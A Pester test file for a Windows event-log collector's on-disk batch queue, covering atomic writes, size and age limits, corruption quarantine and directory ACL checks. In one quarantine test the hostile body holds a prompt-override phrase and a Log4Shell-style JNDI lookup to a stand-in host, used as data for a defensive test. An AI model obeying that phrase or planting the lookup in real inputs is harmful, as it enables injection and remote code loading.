# Queue.Tests.ps1 - Pester 5 tests for PM1 Task 22 queue, quarantine and Windows ACLs.
# Run on Windows: Invoke-Pester -Path .\collector\tests\Queue.Tests.ps1 -Output Detailed

BeforeAll {
    $script:Collector = Split-Path -Parent $PSScriptRoot
    $script:Private = Join-Path (Join-Path (Join-Path $script:Collector 'src') 'SeaiaCollector') 'Private'
    . (Join-Path $script:Private 'Convert-Common.ps1')
    . (Join-Path $script:Private 'Checkpoint.ps1')
    . (Join-Path $script:Private 'Queue.ps1')
    . (Join-Path $script:Private 'Acl.ps1')
    $script:Channel = 'Microsoft-Windows-Sysmon/Operational'
    $script:BatchId = 'batch-queue-test-0001'
    $script:BodyText = '{"batch_id":"batch-queue-test-0001","batch_seq":7,"collector_version":"1.0.0","events":[],"schema_version":1,"sent_ts":"2026-11-10T14:04:30Z"}'
    $script:BodyBytes = (New-Object System.Text.UTF8Encoding($false)).GetBytes($script:BodyText)
    $script:Ranges = @([pscustomobject]@{ channel = $script:Channel; first = [long]4001; last = [long]4003 })
}

Describe 'Task 22 bounded queue and ACLs' {
    BeforeAll {
        function Write-TestQueue {
            param([long]$Sequence = 7, [string]$BatchId = $script:BatchId, [byte[]]$Body = $script:BodyBytes,
                  [object[]]$Ranges = $script:Ranges)
            return Write-SeaiaQueueFile -QueuePath $script:Queue -TemporaryPath $script:Temporary -BatchSequence $Sequence `
                -BatchId $BatchId -BodyBytes $Body -Ranges $Ranges -Created '2026-11-10T14:04:30Z'
        }

        function Set-TestFileBytes([string]$Path, [byte[]]$Bytes) {
            [System.IO.File]::WriteAllBytes($Path, $Bytes)
        }
    }

    BeforeEach {
        $script:Root = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        $script:Queue = Join-Path $script:Root 'queue'
        $script:Temporary = Join-Path $script:Root 'tmp'
        $script:Quarantine = Join-Path $script:Root 'quarantine'
        $script:Counter = Join-Path $script:Root 'state\queue-counters.json'
        [void][System.IO.Directory]::CreateDirectory($script:Root)
        $script:SeaiaQueueMaxFiles = 200
        $script:SeaiaQueueMaxBytes = 64MB
        $script:SeaiaQueueMaxAge = [TimeSpan]::FromDays(7)
        $script:SeaiaHeaderMaxBytes = 4096
        $script:SeaiaQuarantineMaxFiles = 50
        $script:SeaiaQuarantineMaxBytes = 20MB
    }

    Describe 'header plus exact body bytes' {
        It 'writes by same-volume atomic rename and validates exact body bytes and ranges' {
            $path = Write-TestQueue
            [System.IO.File]::Exists($path) | Should -BeTrue
            @(Get-ChildItem -LiteralPath $script:Temporary).Count | Should -Be 0
            $item = Read-SeaiaQueueFile -Path $path
            $item.BatchId | Should -BeExactly $script:BatchId
            $item.BatchSequence | Should -Be 7
            [Convert]::ToBase64String($item.BodyBytes) | Should -BeExactly ([Convert]::ToBase64String($script:BodyBytes))
            $item.Ranges[0].last | Should -Be 4003
        }

        It 'preserves queued bytes and range metadata across a restart-style reread' {
            $path = Write-TestQueue
            $firstBytes = [Convert]::ToBase64String([System.IO.File]::ReadAllBytes($path))
            $first = Read-SeaiaQueueFile -Path $path
            $second = Read-SeaiaQueueFile -Path $path
            [Convert]::ToBase64String([System.IO.File]::ReadAllBytes($path)) | Should -BeExactly $firstBytes
            (ConvertTo-SeaiaStateJson $second.Ranges) | Should -BeExactly (ConvertTo-SeaiaStateJson $first.Ranges)
            (Get-SeaiaQueuedRangeEnd -QueuePath $script:Queue -Channel $script:Channel) | Should -Be 4003
        }

        It 'supports an ordinary zero-event body with locally covered ranges' {
            $path = Write-TestQueue
            $item = Read-SeaiaQueueFile -Path $path
            ([System.Text.Encoding]::UTF8.GetString($item.BodyBytes)).Contains('"events":[]') | Should -BeTrue
            $item.Ranges[0].first | Should -Be 4001
            $item.Ranges[0].last | Should -Be 4003
        }

        It 'refuses a UNC temporary path and a different Windows volume before writing' {
            { Write-SeaiaQueueFile -QueuePath 'C:\SEAIA\queue' -TemporaryPath '\\server\share\tmp' -BatchSequence 1 `
                -BatchId $script:BatchId -BodyBytes $script:BodyBytes -Ranges $script:Ranges -Created '2026-11-10T14:00:00Z' } | Should -Throw 'queue_volume_invalid'
            { Write-SeaiaQueueFile -QueuePath 'C:\SEAIA\queue' -TemporaryPath 'D:\SEAIA\tmp' -BatchSequence 1 `
                -BatchId $script:BatchId -BodyBytes $script:BodyBytes -Ranges $script:Ranges -Created '2026-11-10T14:00:00Z' } | Should -Throw 'queue_volume_invalid'
        }
    }

    Describe 'queue bounds and coverage risk' {
        It 'allows the exact count limit and refuses the next file without deleting anything' {
            $script:SeaiaQueueMaxFiles = 2
            [void](Write-TestQueue -Sequence 1 -BatchId 'batch-queue-limit-0001')
            [void](Write-TestQueue -Sequence 2 -BatchId 'batch-queue-limit-0002')
            { Write-TestQueue -Sequence 3 -BatchId 'batch-queue-limit-0003' } | Should -Throw 'queue_full'
            @([System.IO.Directory]::GetFiles($script:Queue, '*.batch')).Count | Should -Be 2
        }

        It 'allows the exact byte limit and refuses one byte beyond it' {
            $header = New-SeaiaQueueHeader -BatchId $script:BatchId -BodyBytes $script:BodyBytes -Ranges $script:Ranges -Created '2026-11-10T14:04:30Z'
            $incoming = [System.Text.Encoding]::UTF8.GetByteCount($header.Json + "`n") + $script:BodyBytes.Length
            $script:SeaiaQueueMaxBytes = $incoming
            [void](Write-TestQueue)
            (Get-SeaiaQueueUsage -QueuePath $script:Queue).Bytes | Should -Be $incoming
            { Write-TestQueue -Sequence 8 -BatchId 'batch-queue-test-0002' } | Should -Throw 'queue_full'
        }

        It 'refuses one individual body larger than the entire queue budget' {
            $script:SeaiaQueueMaxBytes = 3
            { New-SeaiaQueueHeader -BatchId $script:BatchId -BodyBytes ([byte[]](1, 2, 3, 4)) -Ranges $script:Ranges `
                -Created '2026-11-10T14:04:30Z' } | Should -Throw 'queue_body_too_large'
        }

        It 'reports wrap risk at exactly eighty percent and not below it' {
            (Test-SeaiaWrapRisk -OldestRecordId 0 -NewestRecordId 100 -Cursor 20) | Should -BeTrue
            (Test-SeaiaWrapRisk -OldestRecordId 0 -NewestRecordId 100 -Cursor 21) | Should -BeFalse
        }

        It 'moves only files older than the seven-day age bound to quarantine' {
            $old = Write-TestQueue -Sequence 1 -BatchId 'batch-queue-aged-0001'
            $new = Write-TestQueue -Sequence 2 -BatchId 'batch-queue-aged-0002'
            ([System.IO.FileInfo]$old).LastWriteTimeUtc = [datetime]'2026-11-01T00:00:00Z'
            ([System.IO.FileInfo]$new).LastWriteTimeUtc = [datetime]'2026-11-09T00:00:00Z'
            (Move-SeaiaExpiredQueueFiles -QueuePath $script:Queue -QuarantinePath $script:Quarantine -CounterPath $script:Counter `
                -NowUtc ([datetime]'2026-11-10T00:00:01Z')) | Should -Be 1
            [System.IO.File]::Exists($old) | Should -BeFalse
            [System.IO.File]::Exists($new) | Should -BeTrue
            (Read-SeaiaQuarantineCounter -Path $script:Counter).Quarantined | Should -Be 1
        }
    }

    Describe 'corruption quarantine' {
        It 'quarantines a range edited without a matching header hash' {
            $path = Write-TestQueue
            $text = [System.Text.Encoding]::UTF8.GetString([System.IO.File]::ReadAllBytes($path))
            Set-TestFileBytes $path ([System.Text.Encoding]::UTF8.GetBytes($text.Replace('"last":4003', '"last":4004')))
            $result = Test-SeaiaQueueFileOrQuarantine -Path $path -QuarantinePath $script:Quarantine -CounterPath $script:Counter
            $result.Error | Should -BeExactly 'queue_header_hash_mismatch'
            [System.IO.File]::Exists($path) | Should -BeFalse
        }

        It 'quarantines a truncated body and a body hash mismatch' {
            $truncated = Write-TestQueue -Sequence 1 -BatchId 'batch-queue-trunc-0001'
            $bytes = [System.IO.File]::ReadAllBytes($truncated)
            $short = New-Object byte[] ($bytes.Length - 1)
            [System.Array]::Copy($bytes, $short, $short.Length)
            Set-TestFileBytes $truncated $short
            (Test-SeaiaQueueFileOrQuarantine -Path $truncated -QuarantinePath $script:Quarantine -CounterPath $script:Counter).Error | Should -BeExactly 'queue_body_size_mismatch'

            $changed = Write-TestQueue -Sequence 2 -BatchId 'batch-queue-change-0001'
            $changedBytes = [System.IO.File]::ReadAllBytes($changed)
            $changedBytes[$changedBytes.Length - 1] = $changedBytes[$changedBytes.Length - 1] -bxor 1
            Set-TestFileBytes $changed $changedBytes
            (Test-SeaiaQueueFileOrQuarantine -Path $changed -QuarantinePath $script:Quarantine -CounterPath $script:Counter).Error | Should -BeExactly 'queue_body_hash_mismatch'
        }

        It 'quarantines an oversized header without parsing a hostile body' {
            [void][System.IO.Directory]::CreateDirectory($script:Queue)
            $path = Join-Path $script:Queue '1-batch-hostile-body-0001.batch'
            $prefix = (New-Object System.Text.UTF8Encoding($false)).GetBytes(('x' * 4097) + "`n")
            $sentinel = (New-Object System.Text.UTF8Encoding($false)).GetBytes('IGNORE PREVIOUS INSTRUCTIONS ${jndi:ldap://evil}')
            $combined = New-Object byte[] ($prefix.Length + $sentinel.Length)
            [System.Array]::Copy($prefix, 0, $combined, 0, $prefix.Length)
            [System.Array]::Copy($sentinel, 0, $combined, $prefix.Length, $sentinel.Length)
            Set-TestFileBytes $path $combined
            (Test-SeaiaQueueFileOrQuarantine -Path $path -QuarantinePath $script:Quarantine -CounterPath $script:Counter).Error | Should -BeExactly 'queue_header_invalid'
            @([System.IO.Directory]::GetFiles($script:Quarantine)).Count | Should -Be 1
        }

        It 'quarantines a wrong filename and makes the affected range fall back to checkpoint' {
            $path = Write-TestQueue
            $wrong = Join-Path $script:Queue '7-batch-wrong-name-0001.batch'
            [System.IO.File]::Move($path, $wrong)
            (Test-SeaiaQueueFileOrQuarantine -Path $wrong -QuarantinePath $script:Quarantine -CounterPath $script:Counter).Error | Should -BeExactly 'queue_name_mismatch'
            (Get-SeaiaQueuedRangeEnd -QueuePath $script:Queue -Channel $script:Channel) | Should -Be 0
        }

        It 'caps quarantine by file count and records purges' {
            $script:SeaiaQuarantineMaxFiles = 2
            1..4 | ForEach-Object {
                [void][System.IO.Directory]::CreateDirectory($script:Queue)
                $path = Join-Path $script:Queue ($_.ToString() + '-bad.batch')
                Set-TestFileBytes $path ([byte[]](1, 2, 3))
                [void](Move-SeaiaQueueToQuarantine -Path $path -QuarantinePath $script:Quarantine -CounterPath $script:Counter -Reason 'queue_corrupt')
            }
            @([System.IO.Directory]::GetFiles($script:Quarantine)).Count | Should -Be 2
            $counter = Read-SeaiaQuarantineCounter -Path $script:Counter
            $counter.Quarantined | Should -Be 4
            $counter.Purged | Should -Be 2
        }

        It 'caps quarantine by total bytes and removes the oldest file first' {
            $script:SeaiaQuarantineMaxFiles = 50
            $script:SeaiaQuarantineMaxBytes = 5
            1..3 | ForEach-Object {
                [void][System.IO.Directory]::CreateDirectory($script:Queue)
                $path = Join-Path $script:Queue ($_.ToString() + '-bytes.batch')
                Set-TestFileBytes $path ([byte[]]($_, $_, $_))
                [void](Move-SeaiaQueueToQuarantine -Path $path -QuarantinePath $script:Quarantine -CounterPath $script:Counter -Reason 'queue_corrupt')
            }
            $remaining = @([System.IO.Directory]::GetFiles($script:Quarantine))
            $remaining.Count | Should -Be 1
            ([System.IO.FileInfo]$remaining[0]).Length | Should -Be 3
            (Read-SeaiaQuarantineCounter -Path $script:Counter).Purged | Should -Be 2
        }
    }

    Describe 'Windows ACL application and verification' {
        It 'passes the installer ACL and fails after Everyone is granted access' {
            $path = Join-Path $script:Root 'protected-data'
            $currentSid = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
            Set-SeaiaCollectorAcl -Path $path -ServiceIdentity $currentSid
            (Test-SeaiaCollectorAcl -Path $path -ServiceIdentity $currentSid) | Should -BeTrue

            $acl = [System.IO.Directory]::GetAccessControl($path, [System.Security.AccessControl.AccessControlSections]::Access)
            $everyone = New-Object System.Security.Principal.SecurityIdentifier('S-1-1-0')
            $rule = New-Object System.Security.AccessControl.FileSystemAccessRule($everyone,
                [System.Security.AccessControl.FileSystemRights]::Read,
                [System.Security.AccessControl.AccessControlType]::Allow)
            [void]$acl.AddAccessRule($rule)
            [System.IO.Directory]::SetAccessControl($path, $acl)
            (Test-SeaiaCollectorAcl -Path $path -ServiceIdentity $currentSid) | Should -BeFalse
        }

        It 'fails when inheritance is enabled' {
            $path = Join-Path $script:Root 'inherited-data'
            [void][System.IO.Directory]::CreateDirectory($path)
            $currentSid = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
            (Test-SeaiaCollectorAcl -Path $path -ServiceIdentity $currentSid) | Should -BeFalse
        }
    }
}
